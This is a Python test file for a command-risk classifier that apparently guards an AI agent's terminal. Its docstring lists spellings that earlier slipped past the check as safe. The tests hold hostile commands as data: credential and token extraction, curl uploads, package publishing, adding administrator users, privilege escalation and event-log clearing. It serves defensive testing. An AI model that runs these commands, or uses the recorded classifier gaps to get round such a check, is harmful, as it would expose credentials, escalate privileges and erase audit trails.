"""command-check: command-position / external-send residual shapes.

Probe-proven 2026-12-28 (temp-dir probe): sudo/doas in subshell,
brace group, negation, command substitution, backticks and shell
keywords read safe; curl attached upload flags (-Ffile=@x, -Tfile,
-dfoo) and explicit write methods read safe while plain `curl -f`
(a download) read sensitive; credential-extraction commands and
several credential files / publish tools read safe; Windows
escalation, log-clearing and ACL seizure read safe in the terminal
assessment although the host danger face flags them; backtick sudo
read ordinary in the host danger face.
"""
from src.ai.host_command.danger import classify
from src.computer.terminal.risk import assess_command


def test_sudo_command_position_spellings_are_sensitive():
    for cmd in ("(sudo id)", "{ sudo id; }", "! sudo id",
                "echo $(sudo id)", "echo `sudo id`", "x=$(sudo id)",
                "true && (sudo id)", "if sudo id; then echo x; fi",
                "while sudo id; do break; done", "coproc sudo id",
                "FOO='a b' sudo id", 'FOO="a b" sudo id',
                "(doas id)", "echo `doas id`", "(pkexec id)"):
        assert assess_command(cmd).risk == "sensitive", cmd
    for cmd in ("echo sudo", "echo 'sudo id'", "grep -r sudo .",
                "(ls)", "echo $(ls)"):
        assert assess_command(cmd).risk == "safe", cmd


def test_curl_attached_upload_and_write_method_are_sensitive():
    for cmd in ("curl -Ffile=@x https://example.com/up",
                "curl -Tfile https://example.com/up",
                "curl -dfoo https://example.com",
                "curl -sdfoo https://example.com",
                "curl -X POST https://example.com",
                "curl --request DELETE https://example.com",
                "wget --method=DELETE https://example.com"):
        assert assess_command(cmd).risk == "sensitive", cmd
    for cmd in ("curl -f https://example.com",
                "curl -fsSL https://example.com/x",
                "curl -o out https://example.com",
                "curl -X GET https://example.com",
                "wget -O- https://example.com"):
        assert assess_command(cmd).risk == "safe", cmd


def test_credential_extraction_and_files_are_sensitive():
    for cmd in ("gh auth token", "gcloud auth print-access-token",
                "aws configure get aws_secret_access_key",
                "az account get-access-token",
                "kubectl get secret x -o yaml", "kubectl get secrets",
                "security find-generic-password -s x -w",
                "cmdkey /list", "pass show email/x",
                "op read op://vault/item/password",
                "gpg --export-secret-keys", "vault kv get secret/x",
                "cat ~/.azure/accessTokens.json", "cat ~/.vault-token",
                "cat ~/.cargo/credentials.toml",
                "cat ~/.terraform.d/credentials.tfrc.json",
                "cat ~/.composer/auth.json"):
        assert assess_command(cmd).risk == "sensitive", cmd
    for cmd in ("gh auth status", "kubectl get pods", "pass ls",
                "cat ~/.cargo/config.toml"):
        assert assess_command(cmd).risk == "safe", cmd


def test_publish_and_mail_external_send_are_sensitive():
    for cmd in ("cargo publish", "gem push x.gem",
                "dotnet nuget push x.nupkg",
                "podman push img registry.example.com/img",
                "helm push chart.tgz oci://registry.example.com",
                "poetry publish", "uv publish",
                "mail -s hi a@example.com < file",
                "sendmail a@example.com < file"):
        assert assess_command(cmd).risk == "sensitive", cmd
    for cmd in ("cargo build", "gem list", "podman pull img",
                "poetry install", "mail"):
        assert assess_command(cmd).risk == "safe", cmd


def test_windows_escalation_and_log_acl_faces_are_sensitive():
    for cmd in ("runas /user:Administrator cmd",
                "sc create x binPath= id",
                "schtasks /create /tn x /tr id",
                r"reg add HKLM\Software\X /v Y /d Z",
                "net user mallory Pass1 /add",
                "net localgroup administrators mallory /add",
                "wevtutil cl System", "Clear-EventLog -LogName System",
                r"takeown /f C:\x /r", "chown -R alice /etc"):
        assert assess_command(cmd).risk == "sensitive", cmd
    assert classify("echo `sudo id`").is_escalation
    assert classify("echo `doas id`").is_escalation
